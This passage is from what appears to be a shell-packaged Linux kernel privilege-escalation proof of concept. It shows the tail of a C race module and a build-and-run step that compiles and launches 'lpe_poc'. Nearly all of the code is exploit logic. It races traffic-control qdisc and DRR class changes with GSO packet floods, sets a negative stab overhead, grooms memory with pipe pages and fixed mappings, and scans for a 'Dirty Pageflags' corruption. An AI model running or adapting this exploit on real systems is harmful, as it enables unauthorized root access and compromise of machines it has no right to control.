		feed_vh->gso_size = (uint16_t)opt.x_gso_size;
		feed_vh->csum_start = 34;
		feed_vh->csum_offset = 16;
		memset(&feed_msg, 0, sizeof(feed_msg));
		feed_iov.iov_base = b;
		feed_iov.iov_len = sizeof(*feed_vh) + feed_frame_len;
		feed_msg.msg_iov = &feed_iov;
		feed_msg.msg_iovlen = 1;
	}

	/* Start the three timing threads: runner, target flood, delete batch. */
	if (pthread_create(&tr, NULL, x_runner, &x) ||
	    pthread_create(&tt, NULL, x_target, &x) ||
	    pthread_create(&td, NULL, x_delete, &x)) {
		return -1;
	}

	/* Wait for all threads to arm, release the runner, then queue the chain. */
	wait_deadline = now_us() + 2000000ULL;
	while ((!__atomic_load_n(&x.runner_ready, __ATOMIC_ACQUIRE) ||
		!__atomic_load_n(&x.target_ready, __ATOMIC_ACQUIRE) ||
		!__atomic_load_n(&x.del_ready, __ATOMIC_ACQUIRE)) &&
	       now_us() < wait_deadline)
		sched_yield();
	__atomic_store_n(&x.runner_go, 1, __ATOMIC_RELEASE);
	while (!__atomic_load_n(&x.runner_entered, __ATOMIC_ACQUIRE) &&
	       now_us() < wait_deadline)
		sched_yield();
	uint64_t t0 = x.t_runner_enter;
	/* Wait one short delay so the runner is inside the qdisc path. */
	wait_until_us(t0 + opt.x_delay1_us);

	/* Queue a chain of GSO frames on X' while the race is active. */
	unsigned int chain_ok = 0, chain_err = 0;
	for (unsigned int i = 0; i < opt.x_chain_count; i++) {
		ssize_t sent;
		do {
			sent = sendmsg(feed_fd, &feed_msg, MSG_DONTWAIT);
		} while (sent < 0 && errno == EINTR);
		if ((size_t)sent == feed_iov.iov_len)
			chain_ok++;
		else
			chain_err++;
	}

	/* Join the timing threads and settle the network state. */
	pthread_join(td, NULL);
	pthread_join(tt, NULL);
	pthread_join(tr, NULL);
	close(feed_fd);
	free((void *)feed_vh);
	__atomic_store_n(&x.stop, 1, __ATOMIC_RELEASE);
	msleep(200);

	/* Report the observed race window and ACK results. */
	log_ok("race: trigger window complete: runner=%lluus target=%lluus delete_batch=%lluus create=%lluus target_sent=%llu target_err=%llu del_ret=%d create_ret=%d chain=%u/%u",
	       (unsigned long long)(x.t_runner_end - x.t_runner_enter),
	       (unsigned long long)(x.t_target_end - x.t_target_start),
	       (unsigned long long)(x.t_del_ret - x.t_del_start),
	       (unsigned long long)(x.t_create_end - x.t_del_start),
	       x.target_sent, x.target_err, x.del_ret, x.create_ret,
	       chain_ok, chain_err);

	/* Turn W's class 4:1 into the vulnerable target and add guard class 4:2. */
	if (add_matchall_classid(nl, x.w_index, W_HANDLE, W_CLASS, 1,
				 "W class 4:1"))
		return -1;
	if (create_drr_class_q(nl, x.w_index, W_HANDLE, W_GUARD_CLASS,
			       NLM_F_CREATE | NLM_F_EXCL, 1U << 20,
			       "create W guard class 4:2", true))
		return -1;
	if (change_qdisc_stab(nl, x.w_index, TC_H_ROOT, W_HANDLE,
			      -64000, "set W negative stab overhead"))
		return -1;

	/* Remove old X guard class, disable W TSO and mark W egress. */
	(void)delete_drr_class(nl, index, X_HANDLE, X_GUARD_CLASS);
	ethtool_set_tso(W_TX, 0);
	if (setup_egress_mark(nl, x.w_index, 0x12345678U, "W egress mark"))
		return -1;
	log_ok("race: trigger primitives ready");
	{
		int fd_ns1 = -1, intx_idx = 0, sndx_idx = 0;
		unsigned char intx_mac[ETH_ALEN];
		struct frag_ctx fc;
		pthread_t ft, ttg, wb[3];
		struct wg_run wbg[3];
		struct trig_ctx tg;
		unsigned int frag_count;
		int *tp_r = NULL, *tp_w = NULL;
		uintptr_t pred_base[MAX_CPUS] = {0};
		int nslots, nwaves = DIRTY_SPRAY_WAVES;
		int predrain_pages, barn_nrx, barn_per, replenish_target;
		int guard_small, guard_big, guard_slow;
		unsigned int trig_qlen;
		size_t promote_bytes;
		uint64_t avail_mb;
		struct tail_watch twctx;
		pthread_t tw;

		/* Scale queue/pipeline sizes to available memory and CPUs. */
		avail_mb = get_available_mem_mb();
		nslots = clamp_int(g_ncpu, 1, MAX_CPUS);
		uint64_t frag_calc = (avail_mb * 600ULL + 1400ULL) / 2800ULL;

		frag_calc = (frag_calc * (uint64_t)nslots + 2ULL) / 4ULL;
		frag_calc = clamp_u64(frag_calc, 256, 900);
		{
			struct rlimit nf;
			if (getrlimit(RLIMIT_NOFILE, &nf) == 0) {
				uint64_t cap = (nf.rlim_cur > 1024 ?
						nf.rlim_cur - 512 : 512) / 2;
				frag_calc = clamp_u64(frag_calc, 64,
						      cap > 64 ? cap : 64);
			}
		}
		frag_count = (unsigned int)frag_calc;
		predrain_pages = clamp_int(12 + (int)((avail_mb * 12ULL + 1400ULL) / 2800ULL), 12, 48);
		barn_nrx = clamp_int(nslots * 4, 8, 32);
		uint64_t barn_target = clamp_u64((avail_mb * 4800ULL + 1400ULL) / 2800ULL, 1024, 12000);
		barn_per = clamp_int((int)(barn_target / (uint64_t)barn_nrx), 64, 600);
		replenish_target = clamp_int(nslots * 100, 200, 1200);
		guard_small = clamp_int(nslots * 8, 16, 64);
		guard_big = guard_small;
		guard_slow = nslots >= 2 ? 4 : 2;
		trig_qlen = (unsigned int)clamp_u64(
			(frag_count * 200ULL + 599ULL) / 600ULL, 32,
			frag_count / 2);
		uint64_t promote_mb = clamp_u64(
			(avail_mb * 64ULL + 1400ULL) / 2800ULL, 16, 256);
		promote_bytes = (size_t)promote_mb << 20;

		/* Report the scaled race parameters so timing can be correlated. */
		log_step("race config: cpus=%d avail=%lluMB tsc=%.0fMHz frag=%u nwaves=%d nslots=%d",
			 nslots, (unsigned long long)avail_mb,
			 g_tsc_hz / 1000000.0, frag_count, nwaves, nslots);
		log_step("race timing: target_start=%uus delete_start=%uus chain=%u*%u gso=%u/%u guard=%d/%d/%d trig_qlen=%u predrain=%d",
			 opt.x_target_start_us, opt.x_delete_start_us,
			 opt.x_chain_count, opt.x_chain_payload,
			 opt.x_gso_payload, opt.x_gso_size,
			 guard_small, guard_big, guard_slow, trig_qlen,
			 predrain_pages);

		/* Allocate the target pipe table. */
		memset(&fc, 0, sizeof(fc));
		fc.pad_r = -1;
		tp_r = calloc(frag_count, sizeof(int));
		tp_w = calloc(frag_count, sizeof(int));
		if (!tp_r || !tp_w)
			return -1;

		/* Promote pageblocks and fill each target pipe with one 8-byte page. */
		promote_unmovable_pages(promote_bytes);
		for (unsigned int j = 0; j < frag_count; j++) {
			int pp[2];
			unsigned long long magic = 0x1111111111111111ULL +
				(unsigned long long)j;
			if (pipe2(pp, O_CLOEXEC))
				return -1;

			(void)fcntl(pp[1], F_SETPIPE_SZ, 8192);
			if (write(pp[1], &magic, 8) != 8)
				return -1;
			tp_r[j] = pp[0];
			tp_w[j] = pp[1];
		}
		fc.tp_r = tp_r;

		/* Padding pipe holds 15 extra pages so double-puts do not underflow. */
		{
			int tpl[2];
			if (pipe2(tpl, O_CLOEXEC))
				return -1;
			for (int k = 0; k < 15; k++) {
				int sp[2];
				unsigned char b[8];
				memset(b, 0x30 + k, sizeof(b));
				if (pipe2(sp, O_CLOEXEC) || write(sp[1], b, 8) != 8 ||
				    splice(sp[0], NULL, tpl[1], NULL, 8, 0) != 8)
					return -1;
				close(sp[0]);
				close(sp[1]);
			}
			fc.pad_r = tpl[0];
			fc.pad_len = 15 * 8;

			int kp[2];
			if (pipe2(kp, O_CLOEXEC))
				return -1;
			/* Keep extra references to the padding pages. */
			(void)fcntl(kp[1], F_SETPIPE_SZ, 1 << 20);
			int kref = 0;
			for (int k = 0; k < 8; k++) {
				if (tee(fc.pad_r, kp[1], (size_t)fc.pad_len, 0) ==
				    (ssize_t)fc.pad_len)
					kref++;
			}
		}

		/* Build the second netns forwarding path used by the frag sender. */
		if (setup_forwarding(nl, x.w_index, peer_index, &fd_ns1,
				     &intx_idx, &sndx_idx, intx_mac)) {
			return -1;
		}
		/* Publish fields needed by the per-wave frag sender thread. */
		fc.fd_ns1 = fd_ns1;
		fc.count = frag_count;
		fc.linear_len = 12000;
		fc.cpu = cpu_for_role(2);

		/* Reserve predrain address ranges for each CPU. */
		for (int c = 0; c < nslots; c++) {
			uintptr_t b = ((uintptr_t)(c + 1)) << 39;
			void *m = mmap((void *)b, (512ULL << 30),
				       PROT_READ | PROT_WRITE,
				       MAP_PRIVATE | MAP_ANONYMOUS |
				       MAP_NORESERVE | MAP_FIXED_NOREPLACE, -1, 0);
			if (m != MAP_FAILED)
				pred_base[c] = b;
		}

		/* Bring loopback up and drain skb sheaves before the trigger. */
		{
			int loi = (int)if_nametoindex("lo");
			if (loi)
				link_up(nl, loi, "bring lo up");
			drain_skb_barn(0x4c50, barn_nrx, barn_per);
		}

		/* Use pfifo_fast under class 4:1 to widen its dequeue race window. */
		if (create_qdisc_kind(nl, x.w_index, W_CLASS, 0x00070000U,
				      NLM_F_CREATE | NLM_F_REPLACE,
				      "pfifo_fast",
				      "replace W cl2 child with pfifo_fast"))
			return -1;

		log_step("reclaim: starting (%d attempts)", nwaves);
		for (int wave = 0; wave < nwaves; wave++) {
			log_step("reclaim: attempt %d/%d", wave + 1, nwaves);
			/* Arm PTE-fault workers and start the frag sender thread. */
			if (dirty_fspray_start(nslots, wave))
				return -1;
			fc.ready = fc.go = fc.done = 0;
			fc.sent = 0;
			fc.errors = 0;
			if (pthread_create(&ft, NULL, frag_sender, &fc))
				return -1;
			while (!__atomic_load_n(&fc.ready, __ATOMIC_ACQUIRE))
				sched_yield();
			/* Refresh skb barn and Z class refill traffic on later waves. */
			if (wave > 0) {
				drain_skb_barn(0x4c50 + wave * 32, barn_nrx, barn_per);
				int rfd = open_raw_pkt_proto(index, (int)Z_CLASS,
							     0, ETH_P_IP);
				if (rfd >= 0) {
					unsigned char rf[64];
					struct mmsghdr rmsgs[32];
					struct iovec riovs[32];
					build_frame(rf, rx_mac, tx_mac, 0x2345);
					for (int k = 0; k < 32; k++) {
						memset(&rmsgs[k], 0, sizeof(rmsgs[k]));
						riovs[k].iov_base = rf;
						riovs[k].iov_len = sizeof(rf);
						rmsgs[k].msg_hdr.msg_iov = &riovs[k];
						rmsgs[k].msg_hdr.msg_iovlen = 1;
					}
					unsigned int rsent = 0;
					while (rsent < (unsigned int)replenish_target) {
						int rn = sendmmsg(rfd, rmsgs, 32,
								  MSG_DONTWAIT);
						if (rn > 0) {
							rsent += (unsigned int)rn;
							scaled_sleep_us(80);
						} else {
							sched_yield();
						}
					}
					close(rfd);
				}
			}
		/* Prepare the paced Z-class trigger thread. */
		memset(&tg, 0, sizeof(tg));
		tg.index = index;
		memcpy(tg.dst, rx_mac, ETH_ALEN);
		memcpy(tg.src, tx_mac, ETH_ALEN);
		tg.duration_us = 200000;
		tg.max_packets = 8;
		tg.gap_us = 20;
		if (pthread_create(&ttg, NULL, x_trigger_thread, &tg))
			return -1;
		while (!__atomic_load_n(&tg.ready, __ATOMIC_ACQUIRE))
			sched_yield();

		/* Build the small guard GSO frame and its W sender socket. */
		unsigned char *sgbuf = NULL;
		size_t sglen = 0;
		struct iovec sgiov;
		struct msghdr sgmsg;
		int sfd = -1;
		if (build_gso_frame(x.w_dst, x.w_src, 512, 64, &sgbuf, &sglen))
			return -1;
		sfd = open_raw_pkt_proto(x.w_index, W_GUARD_CLASS, 1, ETH_P_IP);
		if (sfd < 0)
			return -1;
		memset(&sgmsg, 0, sizeof(sgmsg));
		sgiov.iov_base = sgbuf;
		sgiov.iov_len = sglen;
		sgmsg.msg_iov = &sgiov;
		sgmsg.msg_iovlen = 1;

			/* Fault predrain pages in parallel across all CPUs. */
			{
				struct pre_ctx pc[MAX_CPUS];
				pthread_t pt[MAX_CPUS];
				for (int c = 0; c < nslots; c++) {
					pc[c].cpu = cpu_for_role(c);
					pc[c].base = pred_base[c];
					pc[c].wave = wave;
					pc[c].npages = predrain_pages;
					if (pred_base[c] &&
					    pthread_create(&pt[c], NULL, predrain_thread, &pc[c]))
						pc[c].base = 0;
				}
				for (int c = 0; c < nslots; c++)
					if (pc[c].base)
						pthread_join(pt[c], NULL);
			}

		/* Build the large guard GSO frame and W feed sockets. */
		unsigned char *gbig = NULL;
		size_t gbiglen = 0;
		struct iovec gbiov;
		struct msghdr gbmsg;
		if (build_gso_frame(x.w_dst, x.w_src, 60000, 64, &gbig, &gbiglen))
			return -1;
		int wfeed_fd[8];
		for (int wi = 0; wi < 8; wi++) {
			wfeed_fd[wi] = open_raw_pkt_proto(x.w_index, W_GUARD_CLASS, 1, ETH_P_IP);
			if (wfeed_fd[wi] < 0)
				return -1;
			int sb = 8 * 1024 * 1024;
			setsockopt(wfeed_fd[wi], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
		}
		memset(&gbmsg, 0, sizeof(gbmsg));
		gbiov.iov_base = gbig;
		gbiov.iov_len = gbiglen;
		gbmsg.msg_iov = &gbiov;
		gbmsg.msg_iovlen = 1;
		/* Prepare the slow GSO runner that holds W's qdisc_run. */
		memset(&wbg[0], 0, sizeof(wbg[0]));
		wbg[0].index = x.w_index;
		wbg[0].priority = W_GUARD_CLASS;
		wbg[0].cpu = cpu_for_role(0);
		wbg[0].payload = 65000;
		wbg[0].gso_size = 2;
		wbg[0].count = 1;
		memcpy(wbg[0].dst, x.w_dst, ETH_ALEN);
		memcpy(wbg[0].src, x.w_src, ETH_ALEN);
		if (pthread_create(&wb[0], NULL, w_gso_runner, &wbg[0]))
			return -1;
		while (!__atomic_load_n(&wbg[0].ready, __ATOMIC_ACQUIRE))
			sched_yield();
		/* Release the slow runner and wait briefly for it to enter. */
		pin_cpu(cpu_for_role(1));
		uint64_t t_bgo = now_us();
		__atomic_store_n(&wbg[0].go, 1, __ATOMIC_RELEASE);
		while (!__atomic_load_n(&wbg[0].entered, __ATOMIC_ACQUIRE) &&
		       now_us() < t_bgo + 10000ULL)
			;

		/* Queue small guards; release frag sender on the first one. */
		pin_cpu(cpu_for_role(3));
		{
			int sent_small = 0;
			while (sent_small < guard_small) {
				ssize_t n = sendmsg(sfd, &sgmsg, MSG_DONTWAIT);
				if (n == (ssize_t)sglen) {
					sent_small++;
					if (sent_small == 1) {

						__atomic_store_n(&fc.go, 1, __ATOMIC_RELEASE);
					}
				} else if (n < 0 && (errno == EAGAIN || errno == ENOBUFS)) {
					scaled_sleep_us(20);
				} else {
					break;
				}
			}
		}

		/* Queue large guard GSO frames behind the small guards. */
		{
			int big_sent = 0;
			for (int k = 0; k < guard_big; k++) {
				ssize_t n;
				do {
					n = sendmsg(wfeed_fd[k & 7], &gbmsg, MSG_DONTWAIT);
				} while (n < 0 && (errno == EAGAIN || errno == ENOBUFS));
				if (n == (ssize_t)gbiglen)
					big_sent++;
				else
					break;
			}
		}

		/* Queue the slow GSO tail whose segmentation defines the watch window. */
		{
			unsigned char *gfin = NULL;
			size_t gfinlen = 0;
			struct iovec giov;
			struct msghdr gmsg;
			if (build_gso_frame(x.w_dst, x.w_src, 65000, 4,
					    &gfin, &gfinlen))
				return -1;
			memset(&gmsg, 0, sizeof(gmsg));
			giov.iov_base = gfin;
			giov.iov_len = gfinlen;
			gmsg.msg_iov = &giov;
			gmsg.msg_iovlen = 1;
			int fsent = 0;
			for (int k = 0; k < guard_slow; k++) {
				ssize_t n;
				do {
					n = sendmsg(wfeed_fd[k], &gmsg, MSG_DONTWAIT);
				} while (n < 0 && (errno == EAGAIN || errno == ENOBUFS));
				if (n == (ssize_t)gfinlen)
					fsent++;
				else
					break;
			}
			free(gfin);
		}

		/* Ensure frag sender is released and wait for queued fragments. */
		__atomic_store_n(&fc.go, 1, __ATOMIC_RELEASE);
		while (__atomic_load_n(&fc.sent, __ATOMIC_RELAXED) < frag_count &&
		       !__atomic_load_n(&fc.done, __ATOMIC_ACQUIRE))
			scaled_sleep_us(100);
		/* Watch W's guard/target classes and arm Z when the tail is reached. */
		{
			uint64_t td = now_us() + 7000000ULL;
			memset(&twctx, 0, sizeof(twctx));
			twctx.w_index = x.w_index;
			twctx.go = &tg.go;
			twctx.trig_qlen = trig_qlen;
			if (pthread_create(&tw, NULL, tail_watch_thread, &twctx) == 0)
				while (!__atomic_load_n(&twctx.ready, __ATOMIC_ACQUIRE))
					sched_yield();

			/* Fallback release if the watcher does not fire in time. */
			while (now_us() < td &&
			       !__atomic_load_n(&tg.go, __ATOMIC_ACQUIRE))
				tsc_spin_ref_us(50);
			__atomic_store_n(&tg.go, 1, __ATOMIC_RELEASE);
		}
		/* Give the W class time to drain the collided skb. */
		{
			struct qstats cq;
			uint64_t wd0 = now_us() + 1000000ULL;

			while (now_us() < wd0) {
				if (read_tclass_stats(nl, x.w_index, W_HANDLE,
						      W_CLASS, &cq) == 0 &&
				    cq.have &&
				    (cq.qlen == 0 || (int32_t)cq.qlen < 0))
					break;
				scaled_sleep_us(50);
			}
		}
		/* Report wave traffic, then wake PTE workers and scan for Dirty Pageflags. */
		log_ok("reclaim: trigger complete: frag_sent=%llu/%u frag_err=%llu trigger_pkts=%llu trigger_err=%llu",
		       fc.sent, frag_count, fc.errors, tg.sent, tg.errs);
		if (g_dirty_base_count > 0 && wave < DIRTY_SPRAY_WAVES) {
			dirty_fspray_wake_join(nslots);
			(void)try_dirty_pageflags(tp_r, tp_w, frag_count,
						  g_chk_fd[0],
						  g_chk_fd[1], wave);
		}

		pthread_join(ft, NULL);
		pthread_join(wb[0], NULL);
		pthread_join(ttg, NULL);
		pthread_join(tw, NULL);
		close(sfd);
		for (int wi = 0; wi < 8; wi++)
			close(wfeed_fd[wi]);
		free(sgbuf);
		free(gbig);
		}
		/* Keep target mappings alive if no wave succeeded. */
		log_fail("exploitation failed after all attempts");
		hold_forever("holding mappings after failure");
	}
	return 0;
}
__LPE_SRC_EOF_RACE_RACE_C__

"$CC" -O2 -pthread -static -I"$D/include" -o "$D/lpe_poc" \
    "$D/core/main.c" "$D/core/util.c" "$D/core/userns.c" \
    "$D/net/netlink.c" "$D/dirty/dirty.c" "$D/race/race.c"

"$D/lpe_poc" "$@"
```


